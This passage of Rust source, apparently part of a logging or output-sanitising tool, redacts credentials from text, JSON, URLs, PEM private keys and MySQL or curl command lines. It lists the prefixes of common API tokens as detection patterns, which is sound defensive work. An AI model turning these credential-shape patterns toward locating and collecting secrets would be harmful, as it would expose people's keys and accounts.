                    break;
                }
                // The name of a pair hides nothing itself: the text after it
                // is read on, `//` being perhaps no comment at all.
                i = j;
                continue;
            };
            comment_end = comment_end.max(at);
            if at > j && v.get(at) == Some(&b'\'') {
                let past = loose_string_close(v, at + 1, b'\'').map_or(at + 1, |c| c + 1);
                quoted_value = Some((at, past));
            }
            if at > j {
                let keys = commented.entry(at).or_default();
                *keys += 1;
                if *keys > MAX_KEYS_PER_VALUE {
                    let (next, open) = loose_value_span(v, at, "password")
                        .map_or((at, 0), |span| (span.2, span.3));
                    leave_open(&mut frames, &mut owners, open);
                    edits.push((raw(j), raw(next), EDIT_MASK, REDACTED.to_string()));
                    i = next;
                    continue;
                }
            }
            if sensitive {
                if let Some((start, end, next, open)) = loose_value_span(v, at, &key) {
                    // A block cut at a command (`{{ .p | quote }}`): what is
                    // read next closes it, not the object around it.
                    leave_open(&mut frames, &mut owners, open);
                    // Nothing reads the comment below: what it quotes may be
                    // a secret.
                    if v[j..at].iter().any(|c| matches!(c, b'"' | b'\'')) {
                        edits.push((raw(j), raw(at), EDIT_MASK, REDACTED.to_string()));
                    }
                    edits.push((raw(start), raw(end), EDIT_MASK, REDACTED.to_string()));
                    i = next;
                    continue;
                }
            } else if is_value {
                if let Some(p) = loose_any_span(v, at, &mut bare) {
                    pending.push((owners.last().copied().unwrap_or(0), p.0, p.1, p.2));
                }
            } else if let Some(&q @ (b'"' | b'\'')) = v.get(at)
                && let Some(end) = loose_string_close(v, at + 1, q)
                && key_is_sensitive(&decode_loose(&view[at + 1..end]))
                && let Some(&owner) = owners.last()
                && let Some(frame) = frames.get_mut(owner.wrapping_sub(1))
            {
                *frame |= FRAME_NAMED_SECRET;
            }
        }
        // A single-quoted value is passed whole: quotes inside it are
        // its own.
        i = match v.get(j) {
            Some(&b'\'') => loose_string_close(v, j + 1, b'\'').map_or(j + 1, |c| c + 1),
            _ => j,
        };
    }
    // A text cut short: its open objects end with it.
    while !frames.is_empty() {
        close_frame(&mut frames, &mut pending, v.len(), |s, e, q| {
            edits.push((raw(s), raw(e.min(v.len())), EDIT_MASK, mask_of(s, q)));
        });
    }
    if edits.is_empty() {
        return s.to_string();
    }
    // Spans nest: the widest one at a start is written, a mask before a
    // rewrite of the same bytes, and what lies inside it is dropped.
    edits.sort_by(|a, b| a.0.cmp(&b.0).then(b.1.cmp(&a.1)).then(a.2.cmp(&b.2)));
    let mut out = String::with_capacity(s.len());
    let mut copied = 0;
    for (start, end, kind, text) in edits {
        if end <= copied {
            continue;
        }
        if start < copied {
            // A span that overlaps the last one written without nesting
            // in it: masked to its end.
            hide(&s[copied..end]);
            out.push_str(REDACTED);
        } else {
            if kind == EDIT_MASK {
                // The quotes around a value are written again, not hidden.
                let quote = text.split(REDACTED).next().unwrap_or_default();
                let over = &s[start..end];
                let over = over.strip_prefix(quote).unwrap_or(over);
                hide(over.strip_suffix(quote).unwrap_or(over));
            }
            out.push_str(&s[copied..start]);
            out.push_str(&text);
        }
        copied = end;
    }
    out.push_str(&s[copied..]);
    out
}

/// The `open` blocks a cut value left open are now around what is read.
fn leave_open(frames: &mut Vec<u8>, owners: &mut Vec<usize>, open: usize) {
    let owner = owners.last().copied().unwrap_or(0);
    frames.resize(frames.len() + open, 0);
    owners.resize(frames.len(), owner);
}

/// Close the innermost open block at `end` (exclusive). The `value`s of
/// an object whose name field names a secret are masked through `mask`;
/// a block that is a `value` itself ends that value's span.
fn close_frame(
    frames: &mut Vec<u8>,
    pending: &mut Vec<PendingValue>,
    end: usize,
    mut mask: impl FnMut(usize, usize, Option<u8>),
) {
    let Some(frame) = frames.pop() else {
        return;
    };
    let owner = frames.len() + 1;
    while let Some(&(d, start, value_end, quote)) = pending.last()
        && d == owner
    {
        pending.pop();
        if frame & FRAME_NAMED_SECRET != 0 {
            // A value that starts past the close is still masked to its end.
            let end = if start < end { end } else { usize::MAX };
            mask(start, value_end.min(end), quote);
        }
    }
    if frame & FRAME_VALUE_BLOCK != 0
        && let Some(p) = pending.last_mut()
    {
        p.2 = end;
    }
}

/// The `'` at `i` stands where a key does: after `{` or `,` and blanks.
/// An apostrophe of prose does not.
fn at_key_position(v: &[u8], i: usize) -> bool {
    let blanks = v[..i]
        .iter()
        .rev()
        .take_while(|c| c.is_ascii_whitespace())
        .count();
    charge(blanks);
    i > blanks && matches!(v[i - blanks - 1], b'{' | b',')
}

/// Where the comments of one text end. Every key inside a comment asks for
/// the end of the same one, so what was read once is kept: a text of nothing
/// but keys in a comment costs one reading of it.
#[derive(Default)]
struct Comments {
    /// The last search of `*/`, then of a line's end: from where, and what
    /// was found. It holds for any search started between the two.
    ends: [Option<(usize, Option<usize>)>; 2],
    /// By the end of a comment: past those that follow it.
    past: HashMap<usize, Option<usize>>,
}

impl Comments {
    /// Past the comments (`/* … */`, `// …` up to the line's end) and blanks
    /// at `j`; `None` when a comment never ends.
    fn skip(&mut self, v: &[u8], mut j: usize) -> Option<usize> {
        let mut walked = Vec::new();
        let at = loop {
            let rest = &v[j..];
            let end = if rest.starts_with(b"/*") {
                self.find(v, j + 2, b"*/").map(|at| at + 2)
            } else if rest.starts_with(b"//") {
                self.find(v, j, b"\n")
            } else {
                break Some(j);
            };
            let Some(end) = end else {
                break None;
            };
            if let Some(known) = self.past.get(&end) {
                break *known;
            }
            walked.push(end);
            let blanks = run_len(&v[end..], |c| c.is_ascii_whitespace());
            charge(blanks);
            j = end + blanks;
        };
        self.past.extend(walked.into_iter().map(|end| (end, at)));
        at
    }

    fn find(&mut self, v: &[u8], from: usize, what: &[u8]) -> Option<usize> {
        let last = &mut self.ends[what.len() % 2];
        if let Some((start, found)) = *last
            && start <= from
            && found.is_none_or(|at| from <= at)
        {
            return found;
        }
        let found = v[from..].windows(what.len()).position(|w| w == what);
        charge(found.unwrap_or(v.len() - from));
        let found = found.map(|at| from + at);
        *last = Some((from, found));
        found
    }
}

/// Index of the `quote` that closes a string whose body starts at
/// `from`, a backslash escaping the byte after it; `None` when never
/// closed.
fn loose_string_close(v: &[u8], from: usize, quote: u8) -> Option<usize> {
    let mut j = from;
    while j < v.len() {
        match v[j] {
            c if c == quote => {
                charge(j - from);
                return Some(j);
            }
            b'\\' => j += 2,
            _ => j += 1,
        }
    }
    charge(v.len() - from);
    None
}

/// The span to mask for the value at `j` of the sensitive `key`, and
/// where reading resumes, with how many blocks are open there: `None` when
/// there is nothing to mask.
fn loose_value_span(v: &[u8], j: usize, key: &str) -> Option<(usize, usize, usize, usize)> {
    match *v.get(j)? {
        q @ (b'"' | b'\'') => {
            let close = loose_string_close(v, j + 1, q);
            let end = close.unwrap_or(v.len());
            (end > j + 1).then_some((j + 1, end, close.map_or(v.len(), |c| c + 1), 0))
        }
        b'{' | b'[' => {
            // Single-quoted strings are read too when its strings are.
            let first = v[j + 1..]
                .iter()
                .find(|c| !(c.is_ascii_whitespace() || b"{[".contains(c)));
            let quote = if first == Some(&b'\'') {
                Quote::Single
            } else {
                Quote::Double
            };
            let (len, open) = json_block(&v[j..], quote);
            Some((j, j + len, j + len, open))
        }
        // The rule of keys reads it whole; masked here, its first line would
        // go alone, and leave the key after it.
        b'-' if v[j..].starts_with(KEY_BEGIN.as_bytes()) => None,
        _ => {
            let len = loose_scalar_len(v, j);
            let value = &v[j..j + len];
            let is_number = value
                .first()
                .is_some_and(|c| c.is_ascii_digit() || *c == b'-')
                && value
                    .iter()
                    .all(|c| c.is_ascii_digit() || b"-+.eE".contains(c));
            (len > 0 && masks_by(key, is_number)).then_some((j, j + len, j + len, 0))
        }
    }
}

/// The span of any value at `j` of a `value` key, with its quote: a
/// string with its quotes, a block up to the end of the frame it opens
/// (`usize::MAX` until then), a bare value up to its end.
///
/// `bare`: the end of the last bare value read. One that starts inside it
/// ends there too, and is not read again: `{'value':a{'value':a…`.
fn loose_any_span(v: &[u8], j: usize, bare: &mut usize) -> Option<(usize, usize, Option<u8>)> {
    match *v.get(j)? {
        q @ (b'"' | b'\'') => {
            let end = loose_string_close(v, j + 1, q).map_or(v.len(), |c| c + 1);
            Some((j, end, Some(q)))
        }
        b'{' | b'[' => Some((j, usize::MAX, None)),
        _ => {
            if j >= *bare {
                *bare = j + loose_scalar_len(v, j);
            }
            (*bare > j).then_some((j, *bare, None))
        }
    }
}

/// Length of the bare value (a number, `NaN`, a word) at `j`, blanks
/// after it left out.
fn loose_scalar_len(v: &[u8], j: usize) -> usize {
    let run = run_len(&v[j..], |c| !b",}]\n\r\"".contains(&c));
    v[j..j + run]
        .iter()
        .rposition(|c| !c.is_ascii_whitespace())
        .map_or(0, |p| p + 1)
}

/// A JSON string body decoded leniently: `\uXXXX` and surrogate pairs
/// read, a lone surrogate as U+FFFD, an unknown escape as its character.
fn decode_loose(body: &str) -> String {
    charge(body.len());
    let mut out = String::with_capacity(body.len());
    let mut chars = body.chars();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match chars.next() {
            Some('b') => out.push('\u{8}'),
            Some('f') => out.push('\u{c}'),
            Some('n') => out.push('\n'),
            Some('r') => out.push('\r'),
            Some('t') => out.push('\t'),
            Some('u') => match hex4(chars.as_str()) {
                Some(unit) => {
                    chars.nth(3);
                    out.push(decode_unit(unit, &mut chars));
                }
                None => out.push('u'),
            },
            Some(other) => out.push(other),
            None => {}
        }
    }
    out
}

/// Whether every escape of a string's `body` is one of JSON that whoever
/// reads the text decoded takes for the same thing: not one of a shell or a
/// script, nor a quote, a `#` or a letter written as its code. `coded`: the
/// quotes are written again as their code.
fn reads_the_same(body: &str, coded: bool) -> bool {
    let mut chars = body.chars();
    while let Some(c) = chars.next() {
        if c != '\\' {
            continue;
        }
        let same = match chars.next() {
            Some('u') => hex4(chars.as_str()).is_some_and(|unit| {
                unit > 0x7F || [0x26, 0x3C, 0x3E].contains(&unit) || coded && unit == 0x22
            }),
            Some(c) => "\"\\/bfnrt".contains(c),
            None => false,
        };
        if !same {
            return false;
        }
    }
    true
}

/// The UTF-16 code unit of the four hex digits that start `t`.
fn hex4(t: &str) -> Option<u32> {
    let digits = t.get(..4)?;
    if !digits.bytes().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    u32::from_str_radix(digits, 16).ok()
}

/// The character of `unit`, joined with a low surrogate escape that
/// follows a high one; U+FFFD for a surrogate left alone.
fn decode_unit(unit: u32, rest: &mut std::str::Chars<'_>) -> char {
    if (0xD800..0xDC00).contains(&unit) {
        let low = rest
            .as_str()
            .strip_prefix("\\u")
            .and_then(hex4)
            .filter(|l| (0xDC00..0xE000).contains(l));
        if let Some(low) = low {
            rest.nth(5);
            let code = 0x10000 + ((unit - 0xD800) << 10) + (low - 0xDC00);
            return char::from_u32(code).unwrap_or('\u{FFFD}');
        }
    }
    char::from_u32(unit).unwrap_or('\u{FFFD}')
}

/// A value of a JSON text, with the byte span it fills.
struct Spanned {
    start: usize,
    end: usize,
    node: Node,
}

enum Node {
    /// Every member as written, a key given twice included: the key
    /// decoded, the span of its quoted form, the value.
    Object(Vec<(String, (usize, usize), Spanned)>),
    Array(Vec<Spanned>),
    String(String),
    Number,
    Literal,
}

/// Reads the JSON text `s` (one the parser accepted) with the span of
/// each value, and rewrites only the spans that mask something. `None`
/// when the text does not read as expected (the caller fails closed).
fn redact_json_text(s: &str, depth: usize) -> Option<String> {
    let b = s.as_bytes();
    let mut i = 0;
    let root = read_value(s, b, &mut i, 0)?;
    skip_blanks(b, &mut i);
    if i != b.len() {
        return None;
    }
    let mut edits: Vec<(usize, usize, String)> = Vec::new();
    redact_spanned(&root, depth, &mut edits);
    if edits.is_empty() {
        return Some(s.to_string());
    }
    let mut out = String::with_capacity(s.len());
    let mut copied = 0;
    for (start, end, text) in edits {
        if text == masked_json() {
            hide(&s[start..end]);
        }
        out.push_str(&s[copied..start]);
        out.push_str(&text);
        copied = end;
    }
    out.push_str(&s[copied..]);
    Some(out)
}

fn skip_blanks(b: &[u8], i: &mut usize) {
    while b
        .get(*i)
        .is_some_and(|c| matches!(c, b' ' | b'\t' | b'\n' | b'\r'))
    {
        charge(0);
        *i += 1;
    }
}

/// One value at `*i`, nested `level` deep (bounded like the parser).
fn read_value(s: &str, b: &[u8], i: &mut usize, level: usize) -> Option<Spanned> {
    if level > MAX_DEPTH {
        return None;
    }
    skip_blanks(b, i);
    let start = *i;
    let node = match *b.get(start)? {
        b'{' => {
            *i += 1;
            let mut members = Vec::new();
            skip_blanks(b, i);
            if b.get(*i) == Some(&b'}') {
                *i += 1;
            } else {
                loop {
                    skip_blanks(b, i);
                    let key_start = *i;
                    let key = read_string(s, b, i)?;
                    let key_span = (key_start, *i);
                    skip_blanks(b, i);
                    if b.get(*i) != Some(&b':') {
                        return None;
                    }
                    *i += 1;
                    let value = read_value(s, b, i, level + 1)?;
                    members.push((key, key_span, value));
                    skip_blanks(b, i);
                    match b.get(*i) {
                        Some(b',') => *i += 1,
                        Some(b'}') => {
                            *i += 1;
                            break;
                        }
                        _ => return None,
                    }
                }
            }
            Node::Object(members)
        }
        b'[' => {
            *i += 1;
            let mut items = Vec::new();
            skip_blanks(b, i);
            if b.get(*i) == Some(&b']') {
                *i += 1;
            } else {
                loop {
                    items.push(read_value(s, b, i, level + 1)?);
                    skip_blanks(b, i);
                    match b.get(*i) {
                        Some(b',') => *i += 1,
                        Some(b']') => {
                            *i += 1;
                            break;
                        }
                        _ => return None,
                    }
                }
            }
            Node::Array(items)
        }
        b'"' => Node::String(read_string(s, b, i)?),
        b't' | b'f' | b'n' => {
            while b.get(*i).is_some_and(u8::is_ascii_lowercase) {
                charge(0);
                *i += 1;
            }
            Node::Literal
        }
        c if c == b'-' || c.is_ascii_digit() => {
            while b.get(*i).is_some_and(|c| {
                c.is_ascii_digit() || matches!(c, b'-' | b'+' | b'.' | b'e' | b'E')
            }) {
                charge(0);
                *i += 1;
            }
            Node::Number
        }
        _ => return None,
    };
    Some(Spanned {
        start,
        end: *i,
        node,
    })
}

/// The quoted string at `*i`, decoded by the JSON parser itself.
fn read_string(s: &str, b: &[u8], i: &mut usize) -> Option<String> {
    let start = *i;
    if b.get(start) != Some(&b'"') {
        return None;
    }
    let mut j = start + 1;
    loop {
        charge(0);
        match *b.get(j)? {
            b'"' => break,
            b'\\' => j += 2,
            _ => j += 1,
        }
    }
    *i = j + 1;
    serde_json::from_str::<String>(&s[start..*i]).ok()
}

/// The quoted `***` that replaces a masked value.
fn masked_json() -> String {
    format!("\"{REDACTED}\"")
}

/// [`redact_value`] over a span tree: the same rules, written as edits
/// of the original text, in order.
fn redact_spanned(v: &Spanned, depth: usize, edits: &mut Vec<(usize, usize, String)>) {
    redact_beside(v, depth, false, edits);
}

/// [`runs_client`], for a value read with its place.
fn spanned_runs_client(v: &Spanned) -> bool {
    let is = |v: &Spanned| matches!(&v.node, Node::String(s) if is_client(s));
    match &v.node {
        Node::Array(items) => items.iter().any(is),
        _ => is(v),
    }
}

/// `v`, beside what runs a database client when `client`.
fn redact_beside(v: &Spanned, depth: usize, client: bool, edits: &mut Vec<(usize, usize, String)>) {
    if depth > MAX_DEPTH {
        edits.push((v.start, v.end, masked_json()));
        return;
    }
    match &v.node {
        Node::Object(members) => {
            let pair_secret = members.iter().any(|(k, _, v)| {
                PAIR_NAME_FIELDS.contains(&normalize_key(k).as_str())
                    && matches!(&v.node, Node::String(s) if key_is_sensitive(s))
            });
            let runs = members.iter().any(|(_, _, v)| spanned_runs_client(v));
            let input: std::collections::HashSet<&str> =
                members.iter().map(|(k, _, _)| k.as_str()).collect();
            let mut out: std::collections::HashSet<String> = std::collections::HashSet::new();
            let mut next_suffix: HashMap<String, usize> = HashMap::new();
            for (k, (key_start, key_end), value) in members {
                let key = redact_text(k, depth + 1);
                if key == *k {
                    out.insert(key);
                } else {
                    let key = unique_key(
                        key,
                        |c| input.contains(c) || out.contains(c),
                        &mut next_suffix,
                    );
                    let quoted = serde_json::to_string(&key).unwrap_or_else(|_| masked_json());
                    edits.push((*key_start, *key_end, quoted));
                    out.insert(key);
                }
                let is_number = matches!(value.node, Node::Number);
                if masks_by(k, is_number) || (pair_secret && k.eq_ignore_ascii_case("value")) {
                    edits.push((value.start, value.end, masked_json()));
                } else {
                    redact_beside(value, depth + 1, runs, edits);
                }
            }
        }
        Node::Array(items) => {
            let mut before = None;
            let mut client = client;
            for item in items {
                let text = match &item.node {
                    Node::String(s) => Some(s.as_str()),
                    _ => None,
                };
                let is_number = matches!(item.node, Node::Number);
                if before.is_some_and(|flag| flag_hides(flag, text, is_number)) {
                    edits.push((item.start, item.end, masked_json()));
                } else if let Some(password) = text.filter(|_| client).and_then(client_password) {
                    edits.push((item.start, item.end, format!("\"{password}\"")));
                } else {
                    redact_spanned(item, depth + 1, edits);
                }
                client |= text.is_some_and(is_client);
                before = text;
            }
        }
        Node::String(text) => {
            let options = client.then(|| client_options(text, depth)).flatten();
            let masked = options.unwrap_or_else(|| redact_text(text, depth));
            if masked != *text {
                let quoted = serde_json::to_string(&masked).unwrap_or_else(|_| masked_json());
                edits.push((v.start, v.end, quoted));
            }
        }
        Node::Number | Node::Literal => {}
    }
}

/// Starts before which a rule is known to fail: a failed candidate marks
/// the run it read, and every start inside that run fails the same way.
#[derive(Default)]
struct Dead {
    jwt: usize,
    assignment: usize,
    user_password: usize,
    /// Not a failure: the end of the database client's command line
    /// being read, on which `-p<password>` is a password.
    mysql_until: usize,
    /// Not a failure either: the next `-----END ` (`usize::MAX`: none),
    /// once it was looked for.
    key_end: Option<usize>,
    /// Up to there the lines of a private key are still masked: one of its
    /// header lines was left readable.
    key_until: usize,
    /// Up to there the last word of a key is read again, by the other rules.
    read_again: usize,
    /// The next key after it (or the end of the text): it goes whole by
    /// itself, and no rule reads it from here.
    next_key: usize,
}

impl Dead {
    /// `s[from..to]` was masked. When a private key began there and its
    /// lines go on after one that was left readable, they are still to mask:
    /// up to the next `-----END `, or the end of the key when there is none.
    fn key_goes_on(&mut self, s: &str, from: usize, to: usize) {
        let masked = &s[from..to];
        charge(masked.len());
        let begun = masked.rfind(KEY_BEGIN).map(|at| &masked[at..]);
        if !begun.is_some_and(|key| key.contains("PRIVATE KEY") && !key.contains(KEY_END)) {
            return;
        }
        let b = s.as_bytes();
        let end = match self.key_end {
            Some(end) if to <= end => end,
            _ => find_str(&s[to..], KEY_END).map_or(usize::MAX, |n| to + n),
        };
        self.key_end = Some(end);
        // Its last line is there. Without one, a header line or a line of a
        // key must follow at once.
        let label = b.get(end..).unwrap_or_default();
        let label = &label[..label.len().min(KEY_END.len() + MAX_PEM_LABEL)];
        if !label.windows(11).any(|w| w == b"PRIVATE KEY") {
            let at = to + breaks_len(&b[to..]);
            if header_name(&b[at..]) > 0 || starts_key_line(&b[at..]) {
                self.key_until = usize::MAX;
            }
            return;
        }
        self.key_until = end;
    }
}

/// `s` with `***` in place of each of `spans`, in order and apart, and where
/// each `***` stands.
fn masked_at(s: &str, spans: &[(usize, usize)]) -> (String, Vec<Written>) {
    let mut out = String::with_capacity(s.len());
    let mut masks = Vec::with_capacity(spans.len());
    let mut copied = 0;
    for &(from, to) in spans {
        hide(&s[from..to]);
        out.push_str(&s[copied..from]);
        let at = out.len();
        out.push_str(REDACTED);
        copied = to;
        masks.push(Written {
            plain: (at, out.len()),
            sent: (from, to),
        });
    }
    out.push_str(&s[copied..]);
    (out, masks)
}

/// One pass over `s`: the bytes of each credential shape.
fn shape_spans(s: &str) -> Vec<(usize, usize)> {
    let b = s.as_bytes();
    let mut spans = Vec::new();
    let mut i = 0;
    let mut dead = Dead::default();
    while i < b.len() {
        charge(0);
        // ASCII bytes are always char boundaries, so `&s[i..]` is safe.
        let in_key = i < dead.key_until;
        let s = if i < dead.read_again {
            &s[..dead.next_key]
        } else {
            s
        };
        let found = match b[i] {
            b'"' | b'\'' => json_pair_at(&s[i..]).or_else(|| call_secret_at(s, i)),
            b'\\' if b.get(i + 1) == Some(&b'"') => {
                json_pair_at(&s[i..]).or_else(|| call_secret_at(s, i))
            }
            b'<' => xml_element_at(&s[i..]),
            // Whatever stands before it: a key may follow another at once.
            b'-' if s[i..].starts_with(KEY_BEGIN) => pem_at(&s[i..]),
            // The letter of a written escape (`\\nPASSWORD=…`) is not the
            // first letter of the word after it, unless it is one
            // (`C:\\token=…`): both are read.
            b'n' | b'r' | b't' if i > 0 && b[i - 1] == b'\\' => {
                let mut own = Dead {
                    mysql_until: dead.mysql_until,
                    ..Dead::default()
                };
                secret_at(s, i, false, &mut own)
                    .filter(|_| secret_at(s, i + 1, false, &mut Dead::default()).is_none())
            }
            c if c.is_ascii() && (i == 0 || !is_word_byte(b[i - 1]) || after_escape(b, i)) => {
                // A URL query parameter (`?token=…`) is the query rule's:
                // its value ends at `#`, an assignment's does not.
                let in_query = i > 0 && matches!(b[i - 1], b'?' | b'&');
                secret_at(s, i, in_query, &mut dead)
            }
            _ => None,
        };
        // A rule that hides nothing is no match: the scan always moves on.
        let Some((len, keep)) = found.filter(|(len, keep)| len > keep) else {
            i += 1;
            continue;
        };
        let from = i + keep;
        if i < dead.read_again {
            spans.push((from, i + len));
            i += len;
            continue;
        }
        let is_key = PRIVATE_KEYS.iter().any(|k| s[from..].starts_with(k))
            || in_key && starts_key_line(&b[from..]);
        spans.push((from, i + len));
        dead.key_goes_on(s, from, i + len);
        i += len;
        if is_key && b.get(i).is_some_and(|c| !c.is_ascii_whitespace()) {
            // The last word of a key may be the start of something longer that
            // another rule reads (`eyJ….eyJ…`, `…/db_password=x`): once, that
            // word is read again by them, and what they hide is added.
            let word = b[from..i].iter().rev().take_while(|&&c| is_base64(c));
            let word = word.count();
            charge(word);
            dead.read_again = i;
            if dead.next_key < i {
                let next = find_str(&s[i..], KEY_BEGIN.trim_end());
                dead.next_key = next.map_or(s.len(), |n| i + n);
            }
            i -= word;
        }
    }
    joined(spans, false)
}

/// `b[i]` follows an escape written out: `\\n`, `\\r` or `\\t`.
fn after_escape(b: &[u8], i: usize) -> bool {
    i >= 2 && b[i - 2] == b'\\' && matches!(b[i - 1], b'n' | b'r' | b't')
}

/// Ends a URL part: path, query, fragment, space or quote.
fn ends_url_part(c: char) -> bool {
    matches!(c, '/' | '?' | '#' | '"' | '\'' | '<' | '>') || c.is_whitespace()
}

/// Ends a URL whatever its part: space, quote or angle bracket.
fn ends_url(c: u8) -> bool {
    matches!(c, b'"' | b'\'' | b'<' | b'>') || c.is_ascii_whitespace()
}

/// First index in `h` where `f` holds, counting the bytes read.
fn find_char(h: &str, f: impl Fn(char) -> bool) -> Option<usize> {
    let at = h.find(f);
    charge(at.unwrap_or(h.len()));
    at
}

/// First index of `needle` in `h`, counting the bytes read.
fn find_str(h: &str, needle: &str) -> Option<usize> {
    let at = h.find(needle);
    charge(at.map_or(h.len(), |a| a + needle.len()));
    at
}

/// `scheme://user:pass@host` → `scheme://user:***@host`; a long user with
/// no password (a token used as user) → `scheme://***@host`. A password
/// holding `/`, `?` or `#` ends at the first `@` followed by a host.
fn userinfo_spans(s: &str) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    let mut from = 0;
    while let Some(i) = find_str(&s[from..], "://") {
        from += i + 3;
        let tail = &s[from..];
        let authority_end = find_char(tail, ends_url_part).unwrap_or(tail.len());
        let at = tail[..authority_end]
            .rfind('@')
            .or_else(|| wide_userinfo_end(tail, authority_end));
        let Some(at) = at else {
            from += authority_end;
            continue;
        };
        match tail[..at].find(':') {
            Some(colon) if colon + 1 < at => spans.push((from + colon + 1, from + at)),
            None if at >= 16 => spans.push((from, from + at)),
            _ => {}
        }
        from += at;
    }
    spans
}

/// The `@` ending a `user:password` whose password holds `/`, `?` or `#`:
/// the authority (up to that byte) has `user:` and no port, and an `@`
/// followed by a host comes before any space, quote or next `://`,
/// within [`MAX_WIDE_USERINFO`] bytes.
fn wide_userinfo_end(tail: &str, authority_end: usize) -> Option<usize> {
    let authority = &tail[..authority_end];
    let colon = authority.find(':')?;
    let after = &authority[colon + 1..];
    // `host:8080/path/@me` is a port and a path, not a password (so a
    // password of up to 5 digits then `/` is read as a port: kept).
    let port = (1..=5).contains(&after.len()) && after.bytes().all(|c| c.is_ascii_digit());
    if port && tail.as_bytes().get(authority_end) == Some(&b'/') {
        return None;
    }
    let b = tail.as_bytes();
    let stop = b.len().min(authority_end + MAX_WIDE_USERINFO);
    for j in authority_end..stop {
        // The next URL starts a window of its own: windows never overlap.
        if ends_url(b[j]) || b[j..].starts_with(b"://") {
            charge(j - authority_end);
            return None;
        }
        if b[j] == b'@'
            && b.get(j + 1)
                .is_some_and(|&h| h.is_ascii_alphanumeric() || h == b'[')
        {
            charge(j - authority_end);
            return Some(j);
        }
    }
    charge(stop - authority_end);
    None
}

/// `?token=…`, `&password=…`, `&sig=…`: the value becomes `***`.
fn query_spans(s: &str) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    let mut from = 0;
    while let Some(i) = find_char(&s[from..], |c| c == '?' || c == '&') {
        from += i + 1;
        let tail = &s[from..];
        let name_end = find_char(tail, |c: char| c == '=' || c == '&' || ends_url_part(c))
            .unwrap_or(tail.len());
        if !tail[name_end..].starts_with('=') || !query_name_is_sensitive(&tail[..name_end]) {
            continue;
        }
        from += name_end + 1;
        let value = &s[from..];
        let len = find_char(value, |c: char| {
            c == '&' || c == '#' || ends_url_part(c) && c != '/'
        })
        .unwrap_or(value.len());
        if len > 0 {
            spans.push((from, from + len));
        }
        from += len;
    }
    spans
}

/// Standard base64, padded or not (clients send both).
const BASE64_ANY_PADDING: base64::engine::GeneralPurpose = base64::engine::GeneralPurpose::new(
    &base64::alphabet::STANDARD,
    base64::engine::GeneralPurposeConfig::new()
        .with_decode_padding_mode(base64::engine::DecodePaddingMode::Indifferent),
);

fn is_basic_credential(token: &str) -> bool {
    use base64::Engine as _;
    charge(token.len());
    BASE64_ANY_PADDING
        .decode(token)
        .is_ok_and(|raw| raw.contains(&b':'))
}

fn is_word_byte(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'_'
}

/// Bytes of a name: a word, or words joined by `.` or `-` (`api.key`,
/// `client-secret`).
fn is_name_byte(c: u8) -> bool {
    is_word_byte(c) || c == b'.' || c == b'-'
}

fn run_len(t: &[u8], ok: ByteClass) -> usize {
    let n = t.iter().take_while(|&&c| ok(c)).count();
    charge(n);
    n
}

type ByteClass = fn(u8) -> bool;

/// Prefix, minimum body length, body charset. A body that matches is
/// consumed whole; one that does not was read only up to its minimum
/// length or its end, so no rule here reads a byte twice.
const PREFIXED: &[(&str, usize, ByteClass)] = &[
    ("sk-", 20, |c| {
        c.is_ascii_alphanumeric() || c == b'-' || c == b'_'
    }),
    ("sk_live_", 16, |c| c.is_ascii_alphanumeric()),
    ("sk_test_", 16, |c| c.is_ascii_alphanumeric()),
    ("rk_live_", 16, |c| c.is_ascii_alphanumeric()),
    ("ghp_", 20, |c| c.is_ascii_alphanumeric()),
    ("gho_", 20, |c| c.is_ascii_alphanumeric()),
    ("ghu_", 20, |c| c.is_ascii_alphanumeric()),
    ("ghs_", 20, |c| c.is_ascii_alphanumeric()),
    ("ghr_", 20, |c| c.is_ascii_alphanumeric()),
    ("github_pat_", 22, |c| {
        c.is_ascii_alphanumeric() || c == b'_'
    }),
    ("xoxa-", 10, |c| c.is_ascii_alphanumeric() || c == b'-'),
    ("xoxb-", 10, |c| c.is_ascii_alphanumeric() || c == b'-'),
    ("xoxp-", 10, |c| c.is_ascii_alphanumeric() || c == b'-'),
    // Vauban hop-2 tickets and API keys.
    ("vbw_", 16, |c| {
        c.is_ascii_alphanumeric() || c == b'-' || c == b'_'
    }),
    ("vbn_", 16, |c| {
        c.is_ascii_alphanumeric() || c == b'-' || c == b'_'
    }),
    // GitLab personal access tokens, Google API keys, npm tokens.
    ("glpat-", 20, |c| {
        c.is_ascii_alphanumeric() || c == b'-' || c == b'_'
    }),
    ("AIza", 35, |c| {
        c.is_ascii_alphanumeric() || c == b'-' || c == b'_'
    }),
    ("npm_", 36, |c| c.is_ascii_alphanumeric()),
];

/// Like [`PREFIXED`], but the prefix stays in clear: a Slack incoming
/// webhook keeps its host, its path is the secret.
const KEPT_PREFIXED: &[(&str, usize, ByteClass)] = &[("hooks.slack.com/services/", 20, |c| {
    c.is_ascii_alphanumeric() || c == b'/'
})];

/// Database clients whose `-p<password>` (no space) is a password; on any
/// other command line `-p` is a port or a flag.
const MYSQL_CLIENTS: &[&str] = &[
    "mysql",
    "mysqldump",
    "mysqladmin",
    "mysqlimport",
    "mysqlshow",
    "mysqlcheck",
    "mysqlpump",
    "mysqlsh",
    "mariadb",
    "mariadb-dump",
    "mariadb-admin",
];

/// `program` is one of [`MYSQL_CLIENTS`], with its folder or without.
pub(crate) fn is_client(program: &str) -> bool {
    let name = program.rsplit(['/', '\\']).next();
    name.is_some_and(|n| MYSQL_CLIENTS.contains(&n))
}

/// The item of a list of arguments that starts with `-p`, after a database
/// client: the password goes, the option stays.
fn client_password(item: &str) -> Option<String> {
    let password = item.strip_prefix("-p").filter(|p| !p.is_empty())?;
    hide(password);
    HIDES_WORD.set(true);
    Some(format!("-p{REDACTED}"))
}

/// The key of the half of a pair that names the other.
pub(crate) fn names_pair(key: &str) -> bool {
    PAIR_NAME_FIELDS.contains(&normalize_key(key).as_str())
}

/// `name` is that of a secret.
pub(crate) fn names_secret(name: &str) -> bool {
    key_is_sensitive(name)
}

/// `n` bytes were read by a rule of another module.
pub(crate) fn spend(n: usize) {
    charge(n);
}

/// Options whose value is `user:password` (`curl -u`, `--user`).
const USER_PASSWORD_FLAGS: &[&str] = &["--proxy-user", "--user"];
/// Short options of curl that take no value: they may stand before its `u`
/// in one group (`-sku user:password`), at most [`MAX_FLAG_GROUP`] of them.
const FLAGS_BEFORE_U: &[u8] = b"0123456#GILNORSfgijklnqsv";
